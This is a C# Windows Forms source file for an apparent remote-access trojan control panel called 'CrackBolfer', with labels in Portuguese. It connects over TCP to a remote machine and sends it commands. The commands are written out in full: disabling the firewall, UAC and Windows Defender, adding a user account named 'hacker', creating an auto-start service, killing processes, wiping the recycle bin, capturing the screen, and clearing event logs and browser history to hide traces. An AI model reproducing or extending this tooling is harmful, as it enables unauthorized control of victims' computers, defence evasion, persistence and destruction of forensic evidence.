using CrackBolfer.Shared.Models;
using System.Drawing.Drawing2D;
using System.Net.Sockets;
using System.Text.Json;

namespace CrackBolfer.WebPanel.Forms
{
    public partial class MainControlPanel : Form
    {
        private TcpClient? _client;
        private NetworkStream? _stream;
        private bool _isConnected = false;

        // Controles de conexão
        private TextBox _ipAddressBox;
        private TextBox _portBox;
        private Button _connectButton;
        private Button _disconnectButton;
        private Label _statusLabel;

        // Controles básicos
        private Button _captureScreenButton;
        private Button _executeBypassButton;
        private TextBox _systemCommandBox;
        private Button _executeCommandButton;
        private ComboBox _bypassTypeCombo;

        // Operações avançadas
        private Button _createFoldersButton;
        private Button _shutdownButton;
        private Button _restartButton;
        private Button _lockButton;
        private Button _killExplorerButton;
        private Button _startExplorerButton;
        private Button _clearRecycleButton;
        private Button _screenshotButton;
        private Button _disableFirewallButton;
        private TextBox _processNameBox;
        private Button _killProcessButton;
        private Button _startProcessButton;
        private Button _hideTaskbarButton;
        private Button _showTaskbarButton;
        private Button _changeWallpaperButton;
        private Button _disableUACButton;
        private Button _enableUACButton;
        private Button _disableDefenderButton;
        private TextBox _newUsernameBox;
        private TextBox _newPasswordBox;
        private Button _createUserButton;
        private TextBox _serviceNameBox;
        private Button _installServiceButton;

        // Display e logs
        private PictureBox _screenDisplay;
        private ListBox _logList;

        public MainControlPanel()
        {
            InitializeComponent();
            InitializeCustomComponents();
            ApplyDarkHackerTheme();
        }

        private void InitializeCustomComponents()
        {
            // Configuração da janela principal - Tamanho responsivo
            this.Size = new Size(1200, 800);
            this.Text = "CrackBolfer - Painel de Controle Remoto Avançado";
            this.StartPosition = FormStartPosition.CenterScreen;
            this.FormBorderStyle = FormBorderStyle.Sizable;
            this.MaximizeBox = true;
            this.MinimumSize = new Size(1000, 600);

            // Painel de Conexão
            var connectionPanel = CreatePanel("🔌 Conexão", new Point(20, 20), new Size(300, 180));
            _ipAddressBox = CreateTextBox("127.0.0.1", new Point(20, 50), new Size(130, 30));
            _portBox = CreateTextBox("8888", new Point(160, 50), new Size(130, 30));
            _connectButton = CreateButton("🔗 Conectar", new Point(20, 90), new Size(130, 35), ButtonType.Primary);
            _disconnectButton = CreateButton("❌ Desconectar", new Point(160, 90), new Size(130, 35), ButtonType.Danger);
            _disconnectButton.Enabled = false;
            _statusLabel = CreateLabel("Desconectado", new Point(20, 140), new Size(260, 25), LabelType.Status);

            connectionPanel.Controls.AddRange(new Control[] { 
                CreateLabel("Endereço IP:", new Point(20, 30), new Size(130, 20), LabelType.Label),
                CreateLabel("Porta:", new Point(160, 30), new Size(130, 20), LabelType.Label),
                _ipAddressBox, _portBox, _connectButton, _disconnectButton, _statusLabel 
            });

            // Controles Básicos
            var basicPanel = CreatePanel("🎮 Controles", new Point(20, 220), new Size(300, 180));
            _captureScreenButton = CreateButton("📺 Capturar Tela", new Point(20, 50), new Size(130, 35), ButtonType.Primary);
            _executeBypassButton = CreateButton("🧹 Executar Bypass", new Point(160, 50), new Size(130, 35), ButtonType.Warning);
            _systemCommandBox = CreateTextBox("cmd", new Point(20, 100), new Size(260, 30));
            _executeCommandButton = CreateButton("▶️ Executar", new Point(20, 140), new Size(260, 35), ButtonType.Success);
            _bypassTypeCombo = CreateComboBox(new Point(20, 180), new Size(260, 30));

            basicPanel.Controls.AddRange(new Control[] {
                CreateLabel("Comando do Sistema:", new Point(20, 30), new Size(260, 20), LabelType.Label),
                CreateLabel("Tipo de Bypass:", new Point(20, 150), new Size(260, 20), LabelType.Label),
                _captureScreenButton, _executeBypassButton, _systemCommandBox, _executeCommandButton, _bypassTypeCombo
            });

            // Operações Avançadas
            var advancedPanel = CreatePanel("🔧 Operações Avançadas", new Point(20, 420), new Size(300, 400));
            advancedPanel.AutoScroll = true;

            // Controle do Sistema
            var systemTitle = CreateLabel("🖥️ Controle do Sistema", new Point(20, 30), new Size(340, 25), LabelType.SectionTitle);
            _createFoldersButton = CreateButton("📁 Criar Pastas", new Point(20, 70), new Size(110, 30), ButtonType.Success);
            _shutdownButton = CreateButton("⏻ Desligar PC", new Point(140, 70), new Size(110, 30), ButtonType.Danger);
            _restartButton = CreateButton("🔄 Reiniciar", new Point(260, 70), new Size(110, 30), ButtonType.Warning);
            _lockButton = CreateButton("🔒 Bloquear", new Point(20, 110), new Size(110, 30), ButtonType.Danger);
            _screenshotButton = CreateButton("📸 Screenshot", new Point(140, 110), new Size(110, 30), ButtonType.Purple);
            _clearRecycleButton = CreateButton("🗑️ Limpar", new Point(260, 110), new Size(110, 30), ButtonType.Warning);

            // Controle de Processos
            var processTitle = CreateLabel("💀 Controle de Processos", new Point(20, 160), new Size(340, 25), LabelType.SectionTitle);
            _killExplorerButton = CreateButton("💀 Matar Explorer", new Point(20, 200), new Size(110, 30), ButtonType.Danger);
            _startExplorerButton = CreateButton("🚀 Iniciar Explorer", new Point(140, 200), new Size(110, 30), ButtonType.Success);
            _disableFirewallButton = CreateButton("🔥 Desativar Firewall", new Point(260, 200), new Size(110, 30), ButtonType.Danger);
            _processNameBox = CreateTextBox("notepad", new Point(20, 240), new Size(200, 25));
            _killProcessButton = CreateButton("💀 Matar Processo", new Point(20, 275), new Size(110, 30), ButtonType.Danger);
            _startProcessButton = CreateButton("🚀 Iniciar Processo", new Point(140, 275), new Size(110, 30), ButtonType.Success);

            // Controle de Interface
            var interfaceTitle = CreateLabel("🎨 Controle de Interface", new Point(20, 320), new Size(340, 25), LabelType.SectionTitle);
            _hideTaskbarButton = CreateButton("🙈 Ocultar Barra", new Point(20, 360), new Size(110, 30), ButtonType.Gray);
            _showTaskbarButton = CreateButton("👁️ Mostrar Barra", new Point(140, 360), new Size(110, 30), ButtonType.Success);
            _changeWallpaperButton = CreateButton("🖼️ Mudar Papel", new Point(260, 360), new Size(110, 30), ButtonType.Purple);

            // Controle de Segurança
            var securityTitle = CreateLabel("⚠️ Controle de Segurança", new Point(20, 390), new Size(340, 25), LabelType.SectionTitle);
            _disableUACButton = CreateButton("⚠️ Desativar UAC", new Point(20, 430), new Size(110, 30), ButtonType.Danger);
            _enableUACButton = CreateButton("✅ Ativar UAC", new Point(140, 430), new Size(110, 30), ButtonType.Success);
            _disableDefenderButton = CreateButton("🛡️ Desativar Defender", new Point(260, 430), new Size(110, 30), ButtonType.Danger);

            // Gestão de Sistema
            var systemMgmtTitle = CreateLabel("👤 Gestão de Sistema", new Point(20, 480), new Size(340, 25), LabelType.SectionTitle);
            _newUsernameBox = CreateTextBox("hacker", new Point(20, 520), new Size(160, 25));
            _newPasswordBox = CreateTextBox("123456", new Point(200, 520), new Size(160, 25));
            _newPasswordBox.UseSystemPasswordChar = true;
            _createUserButton = CreateButton("👤 Criar Usuário", new Point(20, 555), new Size(340, 30), ButtonType.Success);
            _serviceNameBox = CreateTextBox("Spooler", new Point(20, 600), new Size(200, 25));
            _installServiceButton = CreateButton("🔧 Instalar Serviço", new Point(20, 635), new Size(340, 30), ButtonType.Success);

            advancedPanel.Controls.AddRange(new Control[] {
                systemTitle, _createFoldersButton, _shutdownButton, _restartButton, _lockButton, _screenshotButton, _clearRecycleButton,
                processTitle, _killExplorerButton, _startExplorerButton, _disableFirewallButton, _processNameBox, _killProcessButton, _startProcessButton,
                interfaceTitle, _hideTaskbarButton, _showTaskbarButton, _changeWallpaperButton,
                securityTitle, _disableUACButton, _enableUACButton, _disableDefenderButton,
                systemMgmtTitle, CreateLabel("Novo Usuário:", new Point(20, 500), new Size(160, 20), LabelType.Label),
                CreateLabel("Senha:", new Point(200, 500), new Size(160, 20), LabelType.Label),
                _newUsernameBox, _newPasswordBox, _createUserButton,
                CreateLabel("Nome do Serviço:", new Point(20, 580), new Size(200, 20), LabelType.Label),
                _serviceNameBox, _installServiceButton
            });

            // Display da Tela
            var screenPanel = CreatePanel("🖥️ Display da Tela", new Point(340, 20), new Size(600, 400));
            _screenDisplay = new PictureBox
            {
                Location = new Point(20, 50),
                Size = new Size(560, 330),
                BackColor = Color.Black,
                BorderStyle = BorderStyle.FixedSingle,
                SizeMode = PictureBoxSizeMode.Zoom
            };
            screenPanel.Controls.Add(_screenDisplay);

            // Logs do Sistema
            var logPanel = CreatePanel("📋 Logs do Sistema", new Point(340, 440), new Size(600, 320));
            _logList = new ListBox
            {
                Location = new Point(20, 50),
                Size = new Size(560, 250),
                BackColor = Color.Black,
                ForeColor = Color.FromArgb(0, 255, 136),
                Font = new Font("Consolas", 9),
                BorderStyle = BorderStyle.FixedSingle
            };
            logPanel.Controls.Add(_logList);

            // Adicionar todos os painéis ao formulário
            this.Controls.AddRange(new Control[] { 
                connectionPanel, basicPanel, advancedPanel, screenPanel, logPanel 
            });

            // Configurar eventos
            SetupEventHandlers();
            PopulateBypassTypes();
            DisableAllButtons();
        }

        private Panel CreatePanel(string title, Point location, Size size)
        {
            var panel = new Panel
            {
                Location = location,
                Size = size,
                BackColor = Color.FromArgb(17, 17, 17),
                BorderStyle = BorderStyle.FixedSingle
            };

            var titleLabel = new Label
            {
                Text = title,
                Location = new Point(10, 10),
                Size = new Size(size.Width - 20, 25),
                ForeColor = Color.FromArgb(0, 255, 136),
                Font = new Font("Segoe UI", 12, FontStyle.Bold),
                TextAlign = ContentAlignment.MiddleCenter
            };

            panel.Controls.Add(titleLabel);
            return panel;
        }

        private TextBox CreateTextBox(string text, Point location, Size size)
        {
            return new TextBox
            {
                Text = text,
                Location = location,
                Size = size,
                BackColor = Color.FromArgb(26, 26, 26),
                ForeColor = Color.FromArgb(226, 232, 240),
                BorderStyle = BorderStyle.FixedSingle,
                Font = new Font("Segoe UI", 9)
            };
        }

        private Button CreateButton(string text, Point location, Size size, ButtonType type)
        {
            var button = new Button
            {
                Text = text,
                Location = location,
                Size = size,
                FlatStyle = FlatStyle.Flat,
                Font = new Font("Segoe UI", 8, FontStyle.Bold),
                TextAlign = ContentAlignment.MiddleCenter,
                UseVisualStyleBackColor = false
            };

            switch (type)
            {
                case ButtonType.Primary:
                    button.BackColor = Color.FromArgb(0, 255, 136);
                    button.ForeColor = Color.Black;
                    break;
                case ButtonType.Danger:
                    button.BackColor = Color.FromArgb(255, 71, 87);
                    button.ForeColor = Color.White;
                    break;
                case ButtonType.Success:
                    button.BackColor = Color.FromArgb(0, 255, 136);
                    button.ForeColor = Color.Black;
                    break;
                case ButtonType.Warning:
                    button.BackColor = Color.FromArgb(255, 165, 2);
                    button.ForeColor = Color.Black;
                    break;
                case ButtonType.Purple:
                    button.BackColor = Color.FromArgb(165, 94, 234);
                    button.ForeColor = Color.White;
                    break;
                case ButtonType.Gray:
                    button.BackColor = Color.FromArgb(99, 110, 114);
                    button.ForeColor = Color.White;
                    break;
            }

            return button;
        }

        private Label CreateLabel(string text, Point location, Size size, LabelType type)
        {
            var label = new Label
            {
                Text = text,
                Location = location,
                Size = size,
                Font = new Font("Segoe UI", 9)
            };

            switch (type)
            {
                case LabelType.Label:
                    label.ForeColor = Color.FromArgb(160, 174, 192);
                    break;
                case LabelType.Status:
                    label.ForeColor = Color.FromArgb(160, 174, 192);
                    label.Font = new Font("Segoe UI", 10, FontStyle.Bold);
                    break;
                case LabelType.SectionTitle:
                    label.ForeColor = Color.FromArgb(0, 212, 255);
                    label.Font = new Font("Segoe UI", 10, FontStyle.Bold);
                    break;
            }

            return label;
        }

        private ComboBox CreateComboBox(Point location, Size size)
        {
            var combo = new ComboBox
            {
                Location = location,
                Size = size,
                BackColor = Color.FromArgb(26, 26, 26),
                ForeColor = Color.FromArgb(226, 232, 240),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("Segoe UI", 9)
            };
            return combo;
        }

        private void ApplyDarkHackerTheme()
        {
            // Aplicar tema escuro ao formulário principal
            this.BackColor = Color.FromArgb(10, 10, 10);
            this.ForeColor = Color.FromArgb(226, 232, 240);

            // Configurar fonte padrão
            this.Font = new Font("Segoe UI", 9);
        }

        private void SetupEventHandlers()
        {
            _connectButton.Click += ConnectButton_Click;
            _disconnectButton.Click += DisconnectButton_Click;
            _captureScreenButton.Click += CaptureScreenButton_Click;
            _executeBypassButton.Click += ExecuteBypassButton_Click;
            _executeCommandButton.Click += ExecuteCommandButton_Click;
            _createFoldersButton.Click += CreateFoldersButton_Click;
            _shutdownButton.Click += ShutdownButton_Click;
            _restartButton.Click += RestartButton_Click;
            _lockButton.Click += LockButton_Click;
            _killExplorerButton.Click += KillExplorerButton_Click;
            _startExplorerButton.Click += StartExplorerButton_Click;
            _clearRecycleButton.Click += ClearRecycleButton_Click;
            _screenshotButton.Click += ScreenshotButton_Click;
            _disableFirewallButton.Click += DisableFirewallButton_Click;
            _killProcessButton.Click += KillProcessButton_Click;
            _startProcessButton.Click += StartProcessButton_Click;
            _hideTaskbarButton.Click += HideTaskbarButton_Click;
            _showTaskbarButton.Click += ShowTaskbarButton_Click;
            _changeWallpaperButton.Click += ChangeWallpaperButton_Click;
            _disableUACButton.Click += DisableUACButton_Click;
            _enableUACButton.Click += EnableUACButton_Click;
            _disableDefenderButton.Click += DisableDefenderButton_Click;
            _createUserButton.Click += CreateUserButton_Click;
            _installServiceButton.Click += InstallServiceButton_Click;
        }

        private void PopulateBypassTypes()
        {
            _bypassTypeCombo.Items.AddRange(new string[] {
                "ClearAllTraces", "ClearEventLogs", "ClearTempFiles", "ClearRecentFiles",
                "ClearBrowserHistory", "ClearWindowsLogs", "ClearRegistryTraces", "ClearNetworkTraces"
            });
            _bypassTypeCombo.SelectedIndex = 0;
        }

        private void ConnectButton_Click(object sender, EventArgs e)
        {
            try
            {
                _client = new TcpClient();
                _client.Connect(_ipAddressBox.Text, int.Parse(_portBox.Text));
                _stream = _client.GetStream();
                _isConnected = true;

                _connectButton.Enabled = false;
                _disconnectButton.Enabled = true;
                _statusLabel.Text = "Conectado";
                _statusLabel.ForeColor = Color.FromArgb(0, 255, 136);

                EnableAllButtons();
                AddLog("Conexão estabelecida com sucesso!", LogType.Info);
            }
            catch (Exception ex)
            {
                MessageBox.Show($"Erro ao conectar: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
                AddLog($"Erro na conexão: {ex.Message}", LogType.Error);
            }
        }

        private void DisconnectButton_Click(object sender, EventArgs e)
        {
            if (_stream != null) _stream.Close();
            if (_client != null) _client.Close();
            _isConnected = false;

            _connectButton.Enabled = true;
            _disconnectButton.Enabled = false;
            _statusLabel.Text = "Desconectado";
            _statusLabel.ForeColor = Color.FromArgb(160, 174, 192);

            DisableAllButtons();
            AddLog("Conexão encerrada.", LogType.Warning);
        }

        private void EnableAllButtons()
        {
            var buttons = new Button[] {
                _captureScreenButton, _executeBypassButton, _executeCommandButton,
                _createFoldersButton, _shutdownButton, _restartButton, _lockButton,
                _killExplorerButton, _startExplorerButton, _clearRecycleButton,
                _screenshotButton, _disableFirewallButton, _killProcessButton,
                _startProcessButton, _hideTaskbarButton, _showTaskbarButton,
                _changeWallpaperButton, _disableUACButton, _enableUACButton,
                _disableDefenderButton, _createUserButton, _installServiceButton
            };

            foreach (var button in buttons)
            {
                button.Enabled = true;
            }
        }

        private void DisableAllButtons()
        {
            var buttons = new Button[] {
                _captureScreenButton, _executeBypassButton, _executeCommandButton,
                _createFoldersButton, _shutdownButton, _restartButton, _lockButton,
                _killExplorerButton, _startExplorerButton, _clearRecycleButton,
                _screenshotButton, _disableFirewallButton, _killProcessButton,
                _startProcessButton, _hideTaskbarButton, _showTaskbarButton,
                _changeWallpaperButton, _disableUACButton, _enableUACButton,
                _disableDefenderButton, _createUserButton, _installServiceButton
            };

            foreach (var button in buttons)
            {
                button.Enabled = false;
            }
        }

        private void AddLog(string message, LogType type)
        {
            var timestamp = DateTime.Now.ToString("HH:mm:ss");
            var logEntry = $"[{timestamp}] {message}";
            
            _logList.Items.Add(logEntry);
            _logList.SelectedIndex = _logList.Items.Count - 1;

            // Colorir logs baseado no tipo
            switch (type)
            {
                case LogType.Info:
                    _logList.Items[_logList.Items.Count - 1] = logEntry;
                    break;
                case LogType.Warning:
                    _logList.Items[_logList.Items.Count - 1] = logEntry;
                    break;
                case LogType.Error:
                    _logList.Items[_logList.Items.Count - 1] = logEntry;
                    break;
            }
        }

        private async void SendCommand(string command, string type = "system_command")
        {
            if (!_isConnected || _stream == null) return;

            try
            {
                var request = new { type = type, command = command };
                var json = JsonSerializer.Serialize(request);
                var data = System.Text.Encoding.UTF8.GetBytes(json);
                
                await _stream.WriteAsync(data);
                AddLog($"Comando enviado: {command}", LogType.Info);
            }
            catch (Exception ex)
            {
                AddLog($"Erro ao enviar comando: {ex.Message}", LogType.Error);
            }
        }

        // Event handlers para todas as operações
        private void CaptureScreenButton_Click(object sender, EventArgs e)
        {
            SendCommand("capture_screen", "screen_capture");
        }

        private void ExecuteBypassButton_Click(object sender, EventArgs e)
        {
            var bypassType = _bypassTypeCombo.SelectedItem?.ToString() ?? "ClearAllTraces";
            SendCommand(bypassType, "bypass");
        }

        private void ExecuteCommandButton_Click(object sender, EventArgs e)
        {
            var command = _systemCommandBox.Text.Trim();
            if (!string.IsNullOrEmpty(command))
            {
                SendCommand(command);
            }
        }

        private void CreateFoldersButton_Click(object sender, EventArgs e)
        {
            var command = @"cmd /c ""cd %USERPROFILE%\Desktop && mkdir HackerFolder1 HackerFolder2 HackerFolder3 HackerFolder4 HackerFolder5""";
            SendCommand(command);
        }

        private void ShutdownButton_Click(object sender, EventArgs e)
        {
            if (MessageBox.Show("Tem certeza que deseja desligar o PC remoto?", "Confirmação", 
                MessageBoxButtons.YesNo, MessageBoxIcon.Warning) == DialogResult.Yes)
            {
                SendCommand("shutdown /s /t 0");
            }
        }

        private void RestartButton_Click(object sender, EventArgs e)
        {
            if (MessageBox.Show("Tem certeza que deseja reiniciar o PC remoto?", "Confirmação", 
                MessageBoxButtons.YesNo, MessageBoxIcon.Warning) == DialogResult.Yes)
            {
                SendCommand("shutdown /r /t 0");
            }
        }

        private void LockButton_Click(object sender, EventArgs e)
        {
            SendCommand("rundll32 user32.dll,LockWorkStation");
        }

        private void KillExplorerButton_Click(object sender, EventArgs e)
        {
            SendCommand("taskkill /f /im explorer.exe");
        }

        private void StartExplorerButton_Click(object sender, EventArgs e)
        {
            SendCommand("explorer");
        }

        private void ClearRecycleButton_Click(object sender, EventArgs e)
        {
            SendCommand(@"cmd /c ""rd /s /q C:\$Recycle.Bin""");
        }

        private void ScreenshotButton_Click(object sender, EventArgs e)
        {
            var command = @"powershell -Command ""Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('{PrtSc}'); Start-Sleep -Seconds 1; $bitmap = [System.Windows.Forms.Clipboard]::GetImage(); if ($bitmap) { $bitmap.Save('C:\temp\screenshot.png', [System.Drawing.Imaging.ImageFormat]::Png); Write-Host 'Screenshot salvo em C:\temp\screenshot.png' }""";
            SendCommand(command);
        }

        private void DisableFirewallButton_Click(object sender, EventArgs e)
        {
            SendCommand("netsh advfirewall set allprofiles state off");
        }

        private void KillProcessButton_Click(object sender, EventArgs e)
        {
            var processName = _processNameBox.Text.Trim();
            if (!string.IsNullOrEmpty(processName))
            {
                SendCommand($"taskkill /f /im {processName}");
            }
        }

        private void StartProcessButton_Click(object sender, EventArgs e)
        {
            var processName = _processNameBox.Text.Trim();
            if (!string.IsNullOrEmpty(processName))
            {
                SendCommand($"start {processName}");
            }
        }

        private void HideTaskbarButton_Click(object sender, EventArgs e)
        {
            var command = @"powershell -Command ""Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class Win32 { [DllImport(\""user32.dll\"")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow); }'; $taskbar = (Get-Process | Where-Object {$_.ProcessName -eq 'explorer'}).MainWindowHandle; [Win32]::ShowWindow($taskbar, 0)""";
            SendCommand(command);
        }

        private void ShowTaskbarButton_Click(object sender, EventArgs e)
        {
            var command = @"powershell -Command ""Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class Win32 { [DllImport(\""user32.dll\"")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow); }'; $taskbar = (Get-Process | Where-Object {$_.ProcessName -eq 'explorer'}).MainWindowHandle; [Win32]::ShowWindow($taskbar, 5)""";
            SendCommand(command);
        }

        private void ChangeWallpaperButton_Click(object sender, EventArgs e)
        {
            var command = @"powershell -Command ""Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class Win32 { [DllImport(\""user32.dll\"")] public static extern bool SystemParametersInfo(uint uiAction, uint uiParam, string pvParam, uint fWinIni); }'; [Win32]::SystemParametersInfo(0x0014, 0, 'C:\Windows\Web\Wallpaper\Windows\img0.jpg', 0x01 -bor 0x02)""";
            SendCommand(command);
        }

        private void DisableUACButton_Click(object sender, EventArgs e)
        {
            SendCommand(@"reg add HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA /t REG_DWORD /d 0 /f");
        }

        private void EnableUACButton_Click(object sender, EventArgs e)
        {
            SendCommand(@"reg add HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA /t REG_DWORD /d 1 /f");
        }

        private void DisableDefenderButton_Click(object sender, EventArgs e)
        {
            var command = @"powershell -Command ""Set-MpPreference -DisableRealtimeMonitoring $true; Set-MpPreference -DisableIOAVProtection $true; Write-Host 'Windows Defender desativado'""";
            SendCommand(command);
        }

        private void CreateUserButton_Click(object sender, EventArgs e)
        {
            var username = _newUsernameBox.Text.Trim();
            var password = _newPasswordBox.Text.Trim();
            if (!string.IsNullOrEmpty(username) && !string.IsNullOrEmpty(password))
            {
                SendCommand($"net user {username} {password} /add");
            }
        }

        private void InstallServiceButton_Click(object sender, EventArgs e)
        {
            var serviceName = _serviceNameBox.Text.Trim();
            if (!string.IsNullOrEmpty(serviceName))
            {
                SendCommand($"sc create {serviceName} binPath= \"C:\\Windows\\System32\\svchost.exe -k {serviceName}\" start= auto");
            }
        }

        protected override void OnFormClosing(FormClosingEventArgs e)
        {
            if (_stream != null) _stream.Close();
            if (_client != null) _client.Close();
            base.OnFormClosing(e);
        }
    }

    public enum ButtonType
    {
        Primary, Danger, Success, Warning, Purple, Gray
    }

    public enum LabelType
    {
        Label, Status, SectionTitle
    }

    public enum LogType
    {
        Info, Warning, Error
    }
}
